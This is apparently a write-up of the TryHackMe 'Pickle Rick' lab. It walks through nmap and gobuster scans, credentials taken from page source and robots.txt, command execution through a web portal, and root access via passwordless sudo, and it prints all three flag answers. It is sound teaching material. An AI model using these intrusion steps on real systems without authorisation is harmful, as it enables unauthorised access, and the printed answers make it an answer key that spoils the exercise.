# Pickle Rick - TryHackMe 

## Room Information
* **Room:** Pickle Rick
* **Platform:** TryHackMe
* **Difficulty:** Easy
* **Target IP:** `10.49.147.231`

---

## Objective
Help Rick recover the three secret ingredients required to create his potion.

---

## Reconnaissance

### Nmap Scan
```bash
nmap -sC -sV 10.49.147.231
```

**Results:**
<img width="972" height="317" alt="image" src="https://github.com/user-attachments/assets/a6ba30f8-cdc8-43b0-aad7-e0976322e407" />

* `22/tcp` — `open` — `ssh`
* `80/tcp` — `open` — `http`

**Findings:**
* SSH service discovered on port 22.
* Web service discovered on port 80.
* Website title: `"Rick is sup4r cool"`

---

## Web Enumeration

### 1. Source Code Analysis
Accessed the target website at `http://10.49.147.231` and viewed the page source (`Ctrl + U`). Found a hidden HTML comment revealing a username:
```html
<!-- Username: R1ckRul3s -->
```
* **Credential Found:** `Username: R1ckRul3s`
* <img width="1917" height="662" alt="image" src="https://github.com/user-attachments/assets/fb4bcbe9-b74c-497e-81be-c24eb81fb5d4" />
<img width="1376" height="578" alt="image" src="https://github.com/user-attachments/assets/5523afd8-b9ac-4f7c-89c0-e340ac3f7a91" />

### 2. `robots.txt` Enumeration
Navigated to `http://10.49.147.231/robots.txt`, which returned a single string:
```text
Wubbalubbadubdub
```
* **Credential Found:** `Password: Wubbalubbadubdub`
* <img width="920" height="127" alt="image" src="https://github.com/user-attachments/assets/6d085620-cfb9-48cf-8da9-9f6f8826b1fd" />

### 3. Directory Enumeration (Gobuster)
```bash
gobuster dir -u http://10.49.147.231 -w /usr/share/wordlists/dirb/common.txt
```

**Results:**
* `/assets`
* `/robots.txt`
* <img width="777" height="447" alt="image" src="https://github.com/user-attachments/assets/8535d220-f90e-4409-8274-6a53a65dbf06" />

> The `/assets` directory contained several files, including `portal.jpg`, providing a clue that a hidden login portal existed.

---

## Authentication
Accessed the login portal at `http://10.49.147.231/login.php` and authenticated using the discovered credentials:
* **Username:** `R1ckRul3s`
* **Password:** `Wubbalubbadubdub`

**Result:** Successfully authenticated to the Rick Portal (`portal.php`).
<img width="957" height="691" alt="image png" src="https://github.com/user-attachments/assets/ffd9b308-8e7d-43de-be85-9087ce6dfb20" />

---

## Command Execution & Enumeration
The portal provided a web-based command execution interface.
<img width="1631" height="436" alt="image" src="https://github.com/user-attachments/assets/a690c525-a703-4835-89ce-4956d1a86ba6" />

### Verify Current User & Directory
```bash
whoami
```
```text
www-data

```bash
pwd
```
```text
/var/www/html
```

### Enumerate Web Root Files
```bash
ls
```
```text
Sup3rS3cretPickl3Ingred.txt
assets
clue.txt
denied.php
index.html
login.php
portal.php
robots.txt
```

---

## Recovering the Ingredients

### Ingredient #1
Notice that standard commands like `cat` may be disabled on the portal, so `less` was used to read the file:
```bash
less Sup3rS3cretPickl3Ingred.txt
```
```text
mr. meeseek hair
```
* **First Ingredient:** `mr. meeseek hair`
* <img width="957" height="386" alt="image png (2)" src="https://github.com/user-attachments/assets/46884bae-baec-4a51-9f18-c58b7f4fcbdd" />


### Ingredient #2
Enumerated the `/home` directory to look for user files:
```bash
ls /home
```
```text
rick
ubuntu
```

Further enumeration of Rick's home directory (`/home/rick`) revealed the second ingredient:
```bash
less /home/rick/"second ingredients"
```
```text
1 jerry tear
```
* **Second Ingredient:** `1 jerry tear`
* <img width="960" height="496" alt="image png (3)" src="https://github.com/user-attachments/assets/37fb8b5a-b7bd-4795-88b5-5f4d440fed27" />
---

## Privilege Escalation

### Check `sudo` Permissions
```bash
sudo -l
```
*(Revealed `www-data` can run all commands as root without a password).*

### Enumerate Root Directory & Ingredient #3
```bash
sudo ls /root
```
```text
3rd.txt
snap
```

Read the final ingredient file:
```bash
sudo less /root/3rd.txt
```
```text
fleeb juice
```
* **Third Ingredient:** `fleeb juice`
* <img width="961" height="431" alt="image png (4)" src="https://github.com/user-attachments/assets/c2b7ce7b-a350-4168-a829-c7a9299a803e" />

---

## Final Answers

| Ingredient | Answer |
| :--- | :--- |
| **Ingredient #1** | `mr. meeseek hair` |
| **Ingredient #2** | `1 jerry tear` |
| **Ingredient #3** | `fleeb juice` |

---

## Conclusion 
All three secret ingredients were successfully recovered. This room demonstrated:
* Nmap Scanning & Service Enumeration
* Web Enumeration & Source Code Review
* `robots.txt` Inspection & Directory Bruteforcing
* Credential Discovery & Authentication
* Remote Command Execution & Linux Enumeration
* Privilege Escalation via `sudo`
